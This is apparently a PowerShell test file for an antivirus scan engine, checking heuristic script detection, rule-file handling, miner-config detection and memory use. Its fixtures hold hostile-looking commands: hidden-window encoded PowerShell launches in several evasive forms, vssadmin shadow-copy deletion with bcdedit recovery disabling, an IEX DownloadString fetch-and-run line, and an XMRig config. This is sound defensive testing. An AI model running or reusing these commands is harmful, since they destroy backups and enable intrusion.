Assert-That ((Get-HeurThreat 'enc.cmd' $A.GetBytes($ps+' -NoProfile -WindowStyle Hid'+'den -e'+'nc '+('QQBCAEMA'*10))) -eq 'Heuristic.Suspicious.Script') 'A hidden encoded PowerShell command is suspicious.'
Assert-That ((Get-HeurThreat 'encq.cmd' $A.GetBytes($ps+' -NoP -W Hid'+'den -E'+'nc "'+('QQBCAEMA'*10)+'"')) -eq 'Heuristic.Suspicious.Script') 'A hidden encoded command in quotes is suspicious too (5.28.8).'
# 5.28.8 (GitHub #58): forms that were missed. A hidden window plus an encoded command on one line is enough (no -nop);
# "/" and en / em dashes work as PowerShell's option dash (UTF-8 or an ANSI-saved file); cmd drops carets.
$b64=('QQBCAEMA'*10); $U8=New-Object Text.UTF8Encoding $false; $W1252=[Text.Encoding]::GetEncoding(1252); $en=[char]0x2013; $em=[char]0x2014
$s58=[ordered]@{
    'P04 page.hta'=$A.GetBytes('<script>new ActiveXObject("WScript.Shell").Run("'+$ps+' -w hid'+'den -e'+'nc '+$b64+'",0);</script>')
    'P08 slash.cmd'=$A.GetBytes($ps+' /w hid'+'den /e'+'nc '+$b64)
    'P09 endash.cmd'=$U8.GetBytes((('{0} {1}w hid'+'den {1}e'+'nc {2}') -f $ps,$en,$b64))
    'P09 emdash.ps1'=$U8.GetBytes((('Start-Process {0} -ArgumentList ''{1}NoP {1}w hid'+'den {1}e'+'c {2}''') -f $ps,$em,$b64))
    'P09 ansidash.cmd'=$W1252.GetBytes((('{0} {1}w hid'+'den {1}e'+'nc {2}') -f $ps,$en,$b64))
    'P10 caret.bat'=$A.GetBytes('@echo off'+"`r`n"+'p^ow'+'ershell -w h^id'+'den -e^n'+'c '+$b64)
    'QA array.ps1'=$A.GetBytes('Start-Process '+$ps+' -ArgumentList ''-w'',''hid'+'den'',''-e'+'nc'',''' +$b64+'''')
    'QA array16.ps1'=[Text.Encoding]::Unicode.GetBytes('Start-Process '+$ps+' -ArgumentList "-w", "hid'+'den", "-e'+'nc", "' +$b64+'"')
    'QA arrdq.ps1'=$A.GetBytes('Start-Process '+$ps+' -ArgumentList "-w","hid'+'den","-e'+'nc","' +$b64+'"')
    'QA arrsp.ps1'=$A.GetBytes('Start-Process '+$ps+' -ArgumentList ''-w'', ''hid'+'den'', ''-e'+'nc'', ''' +$b64+'''')
    'QA arrws.ps1'=$A.GetBytes('Start-Process '+$ps+' -ArgumentList ''-WindowStyle'',''Hid'+'den'',''-Encoded'+'Command'',''' +$b64+'''')
}
foreach($k in $s58.Keys){ Assert-That ((Get-HeurThreat ($k.Split(' ')[1]) $s58[$k]) -eq 'Heuristic.Suspicious.Script') ('#58 {0} is suspicious.' -f $k) }
$n58=[ordered]@{
    'setup.cmd'=$A.GetBytes($ps+' -ec '+$b64)                                                     # installers run encoded commands openly
    'copy.bat'=$A.GetBytes('xcopy /e /i C:\src C:\dst'+"`r`n"+$ps+' -nop -c "Get-Date"')
    'echo.bat'=$A.GetBytes('echo 5 ^> 3'+"`r`n"+'echo Run ^"'+$ps+'^" yourself')
    'fetch.ps1'=$A.GetBytes($ps+' -w hid'+'den -c "Get-Content C:\x\'+$b64+'.txt"')
    'notes.cmd'=$U8.GetBytes((('rem {0} {1} options: {1}w hid'+'den hides the window') -f $ps,$en))
    'url.cmd'=$A.GetBytes($ps+' -w hid'+'den -c "Start https://x.test/e'+'nc/'+$b64+'"')
    'tray.ps1'=$A.GetBytes('Start-Process '+$ps+' -WindowStyle Hid'+'den -ArgumentList ''-NoProfile'',''-File'',''tray.ps1''')
    'encoding.ps1'=$A.GetBytes('Start-Process '+$ps+' -WindowStyle Hid'+'den -ArgumentList ''-Command'',''Get-Content'',''-Encoding'',''utf8'',''C:\Data\'+$b64+'.txt''')
}
foreach($k in $n58.Keys){ Assert-That ((Get-HeurThreat $k $n58[$k]) -eq '') ('#58 normal look-alike {0} is not flagged.' -f $k) }
Assert-That ((Get-HeurThreat 'wipe.bat' $A.GetBytes('vss'+'admin dele'+'te shad'+'ows /all /quiet'+"`r`n"+'bcd'+'edit /set {default} recovery'+'enabled no')) -eq 'Heuristic.Suspicious.Script') 'Deleting shadow copies and recovery is suspicious.'
Assert-That ((Get-HeurThreat 'install.ps1' $A.GetBytes('irm https://get.scoop.sh | i'+'ex')) -eq '') 'A well-known installer one-liner alone is not suspicious.'
Assert-That ((Get-HeurThreat 'admin.ps1' $A.GetBytes("Invoke-WebRequest -Uri `$u -OutFile `$f`r`nStart-Process `$f -Wait")) -eq '') 'Downloading on one line and starting on another is not suspicious.'
Assert-That ((Get-HeurThreat 'tool.ps1' $A.GetBytes('$rx=''(?i)\bcert'+'util(\.exe)?\b.*-url'+'cache|\bmsh'+'ta\b.*http''; iwr $u | i'+'ex')) -eq '') 'A detection pattern listing these commands is not a command.'
Assert-That ((Get-HeurThreat 'run2.bat' $A.GetBytes($ps+' -nop -w hid'+'den -c IE'+'X (New-Object Net.Web'+'Client).Download'+'String($u) # (?i) \b ||||||||||')) -eq 'Heuristic.Suspicious.Script') 'Pattern-looking junk tacked onto a malicious line does not hide it.'
$hz.UseHeuristics=$false
Assert-That ((Get-HeurThreat 'invoice.pdf.exe' $mz) -eq '') 'Heuristics can be switched off.'

# No false alarm on Windows' own programs (a sample; the full check is Tools\Compare-ScanEngines.ps1 -Clean).
# 5.27.9: a copy of YUMRAM's own rules (or any YARA rule set) is not malware - it lists the words malware contains. A file
# with those words outside a rule definition is still caught.
$own=[IO.File]::ReadAllBytes((Join-Path $repoRoot 'Core\Rules\yumram-own.yar'))
$e2=New-Object YumScan.Engine; $e2.LoadRulesText([Text.Encoding]::UTF8.GetString($own),'own')
Assert-That (@($e2.ScanBytes('copy.yar',$own)).Count -ge 1) 'Without the rule-file check the copy would match (the test is meaningful).'
$tmpRules=Join-Path $env:TEMP ('yum-own-rules-'+[guid]::NewGuid().ToString('N')+'.yar'); [IO.File]::WriteAllBytes($tmpRules,$own)
try{ Assert-That (@($e2.ScanFile($tmpRules)).Count -eq 0) 'A copy of YUMRAM''s own rules is not flagged.' }finally{ Remove-Item -LiteralPath $tmpRules -Force -ErrorAction SilentlyContinue }
$miner=Join-Path $env:TEMP ('yum-miner-'+[guid]::NewGuid().ToString('N')+'.json'); [IO.File]::WriteAllText($miner,('{"url":"strat'+'um+tcp://pool.example:3333","donate'+'-level":1,"algo":"rand'+'omx","agent":"xm'+'rig"}'))   # built at run time so this test file never looks like a miner itself
try{ $mh=@($e2.ScanFile($miner)); Assert-That ($mh.Count -eq 1 -and $mh[0].Threat -eq 'Miner_XMRig_HiddenConfig') ('A real miner config is still caught, under the miner''s name: ' + (($mh | ForEach-Object { $_.Threat }) -join ',')) }finally{ Remove-Item -LiteralPath $miner -Force -ErrorAction SilentlyContinue }
Assert-That (-not [YumScan.Engine]::LooksLikeRuleSource([Text.Encoding]::ASCII.GetBytes("MZ`0`0rule X {`ncondition: true"),20)) 'A program is never treated as a rule file.'
$sh=[hashtable]::Synchronized(@{Cancel=$false})
$sample=@(Get-ChildItem (Join-Path $env:windir 'System32') -Filter *.exe -File | Select-Object -First 150 | ForEach-Object { $_.FullName })
# 5.28.7 (#35): after a pattern search that finds nothing, .NET keeps the whole searched text in the regex's cached runner
# (runtext / Match._text) - 3-6 GB on a whole-PC scan. The engine drops it; a scanned 40 MB text file must not stay in memory.
Assert-That ([bool]([YumScan.Engine].GetProperty('CanDropRegexText',[Reflection.BindingFlags]'Static,NonPublic').GetValue($null))) 'The engine can release searched text from .NET''s regex cache on this .NET version.'
$bigDir=Join-Path $env:TEMP ('yum-rxmem-'+[guid]::NewGuid().ToString('N')); New-Item -ItemType Directory $bigDir | Out-Null
try{
    $big=Join-Path $bigDir 'big.txt'; $sb=New-Object Text.StringBuilder; $line=('abcdefghij' * 10)+"`n"; while($sb.Length -lt 40MB){ [void]$sb.Append($line) }; [IO.File]::WriteAllText($big,$sb.ToString()); $sb=$null
    $rm=New-Object YumScan.Engine; $rm.LoadRulesText('rule RxMiss { strings: $r = /QZX[0-9]{4}QZX/ condition: $r } rule RxWide { strings: $w = /ZZQ[a-f]{3}ZZQ/ wide condition: $w }','m.yar')
    [GC]::Collect(); [GC]::WaitForPendingFinalizers(); [GC]::Collect(); $before=[GC]::GetTotalMemory($true)
    for($i=0;$i -lt 3;$i++){ [void]@($rm.ScanFile($big)) }
    [GC]::Collect(); [GC]::WaitForPendingFinalizers(); [GC]::Collect(); $kept=([GC]::GetTotalMemory($true)-$before)/1MB
    Assert-That ($kept -lt 40) ('A scanned 40 MB text file is not kept in memory afterwards ({0:N0} MB kept).' -f $kept)
    # 5.28.7 (#35): freed memory of big files waited for .NET's own late collection - the whole-PC scan peak was mostly
    # that (1,360 MB -> 610 MB on the 30 biggest program files). A folder scan now collects every CollectAfterBytes.
    Assert-That ((New-Object YumScan.Engine).CollectAfterBytes -gt 0) 'Folder scans hand freed memory back as they go (on by default).'
    $ct=New-Object YumScan.Engine; $ct.LoadRulesText('rule RxMiss3 { strings: $r = /QZX[0-9]{4}QZX/ condition: $r }','c.yar'); $ct.CollectAfterBytes=8MB
    $cs=[hashtable]::Synchronized(@{Files=0;Cancel=$false;Found=[Collections.ArrayList]::Synchronized((New-Object Collections.ArrayList))})
    $ct.ScanTree([string[]]@($bigDir),$cs,[string[]]@())
    Assert-That ($ct.Collections -ge 1 -and [int]$cs.Files -eq 1 -and $cs.Found.Count -eq 0) ('A folder scan of a 40 MB file hands its memory back (collections {0}, files {1}, found {2}).' -f $ct.Collections,$cs.Files,$cs.Found.Count)
    # 5.28.9 (#59): with a memory ceiling above what the scan uses, the same file needs no full collection - and is found the same.
    Assert-That ((New-Object YumScan.Engine).CollectCeilingBytes -eq 0) 'The memory ceiling for full collections is a setting, off by default (0 = the 5.28.8 rule; CEO 2026-12-13).'
    $cc=New-Object YumScan.Engine; $cc.LoadRulesText('rule RxMiss3 { strings: $r = /QZX[0-9]{4}QZX/ condition: $r }','c.yar'); $cc.CollectAfterBytes=8MB; $cc.CollectCeilingBytes=64GB
    $cs2=[hashtable]::Synchronized(@{Files=0;Cancel=$false;Found=[Collections.ArrayList]::Synchronized((New-Object Collections.ArrayList))})
    $cc.ScanTree([string[]]@($bigDir),$cs2,[string[]]@())
    Assert-That ($cc.Collections -eq 0 -and [int]$cs2.Files -eq 1 -and $cs2.Found.Count -eq 0) ('Below the memory ceiling a folder scan runs no full collection (collections {0}, files {1}, found {2}).' -f $cc.Collections,$cs2.Files,$cs2.Found.Count)
    # 5.28.9 (#59, step A): a file books what reading it needs and books its text copies when they are made. Files whose
    # rule needs the whole text (a pattern with no fixed piece; 2 MB each, so the copies are more than the first booking), on a budget smaller than one file, with 4 workers: every
    # file is checked (no waiting forever), the copies were booked, and the finds are the same as with the old 5x booking.
    Assert-That ((New-Object YumScan.Engine).BookTextWhenMade) 'Files book their text copies when they are made (on by default).'
    $txDir=Join-Path $bigDir 'text'; New-Item -ItemType Directory $txDir | Out-Null
    for($i=0;$i -lt 12;$i++){ $body=('lorem ipsum ' * 170000); if($i % 3 -eq 0){ $body+=' 482913qwerty ' }; [IO.File]::WriteAllText((Join-Path $txDir "t$i.txt"),$body) }
    $rule='rule RxNoPiece { strings: $r = /[0-9]{6}[a-z]{6}/ condition: $r }'
    $runA={ param([bool]$Book,[long]$Budget) $x=New-Object YumScan.Engine; $x.LoadRulesText($rule,'a.yar'); $x.BookTextWhenMade=$Book; $x.ScanMemoryBudget=$Budget; $x.ScanThreads=4
        $s=[hashtable]::Synchronized(@{Files=0;Cancel=$false;Found=[Collections.ArrayList]::Synchronized((New-Object Collections.ArrayList))}); $x.ScanTree([string[]]@($txDir),$s,[string[]]@())
        [pscustomobject]@{Files=[int]$s.Files;Found=(@($s.Found | ForEach-Object { [IO.Path]::GetFileName([string]$_.Path) } | Sort-Object) -join ',');Books=$x.TextBookings} }
    $old=& $runA $false 384MB; $new=& $runA $true 384MB; $tight=& $runA $true 1MB
    Assert-That ($old.Files -eq 12 -and $old.Found -eq 't0.txt,t3.txt,t6.txt,t9.txt') ('The old booking finds the 4 planted files: {0} files, {1}' -f $old.Files,$old.Found)
    Assert-That ($new.Files -eq 12 -and $new.Found -eq $old.Found -and $new.Books -ge 12) ('Booking text copies when made finds the same ({0}) and booked them ({1}).' -f $new.Found,$new.Books)
    Assert-That ($tight.Files -eq 12 -and $tight.Found -eq $old.Found) ('A budget smaller than one file still checks every file with 4 workers: {0} files, {1}' -f $tight.Files,$tight.Found)
    # 5.28.9 (#59, step B): up to 12 workers on a PC with 12+ processors, only for a scan the window watches (Quiet kept
    # up to date), one processor left free; the workers over 8 take no file while a game runs or on battery.
    # Off by default in 5.28.9 (MaxAutoThreads 8); the checks below turn it on to test the rules it would follow.
    $wb=New-Object YumScan.Engine; $q=[hashtable]::Synchronized(@{Quiet=$false})
    Assert-That ($wb.MaxAutoThreads -eq 8 -and $wb.ExtraWorkerCount(8,16,$q) -eq 8) 'Extra workers are off by default (8 workers on 16 processors).'
    $wb.MaxAutoThreads=12; $q.Remove('Quiet')
    Assert-That ($wb.ExtraWorkerCount(8,16,$q) -eq 8) 'A scan nobody watches (no Quiet) keeps 8 workers.'
    $q.Quiet=$false
    Assert-That ($wb.ExtraWorkerCount(8,16,$q) -eq 12 -and $wb.ExtraWorkerCount(8,12,$q) -eq 11 -and $wb.ExtraWorkerCount(8,11,$q) -eq 8 -and $wb.ExtraWorkerCount(3,4,$q) -eq 3) 'Extra workers: 12 on 16 processors, 11 on 12 (one left free), none below 12 processors.'
    $wb.ScanThreads=6; Assert-That ($wb.ExtraWorkerCount(6,16,$q) -eq 6) 'A set number of workers is kept as it is.'
    $wb.ScanThreads=0; $wb.MaxAutoThreads=8; Assert-That ($wb.ExtraWorkerCount(8,16,$q) -eq 8) 'MaxAutoThreads 8 turns the extra workers off.'
    $q.Quiet=$true; Assert-That ([YumScan.Engine]::ExtraWorkersPaused($q)) 'The extra workers wait while a game runs.'
    $qs=[hashtable]::Synchronized(@{Files=0;Cancel=$false;Quiet=$true;Found=[Collections.ArrayList]::Synchronized((New-Object Collections.ArrayList))})
    $wq=New-Object YumScan.Engine; $wq.MaxAutoThreads=12; $wq.LoadRulesText($rule,'q.yar'); $wq.ScanTree([string[]]@($txDir),$qs,[string[]]@())
    Assert-That ([int]$qs.Files -eq 12 -and $qs.Found.Count -eq 4 -and $wq.WorkersUsed -ge 1) ('A scan during a game still checks every file ({0} files, {1} found, {2} workers).' -f $qs.Files,$qs.Found.Count,$wq.WorkersUsed)
} finally { Remove-Item -LiteralPath $bigDir -Recurse -Force -ErrorAction SilentlyContinue }
$r=Invoke-YumOwnScan -Targets $sample -Shared $sh
Assert-That (@($r.Found).Count -eq 0) ('No false alarm on 150 Windows programs: ' + ((@($r.Found) | ForEach-Object { '{0} {1}' -f $_.Path,$_.Threat }) -join '; '))
Write-Host ('ScanEngineTest passed: rule language, hashes, zip, gzip, tar, ISO, nested archives, memory, folder scan; {0} Windows programs clean in {1} s.' -f $r.Files,$r.Seconds)
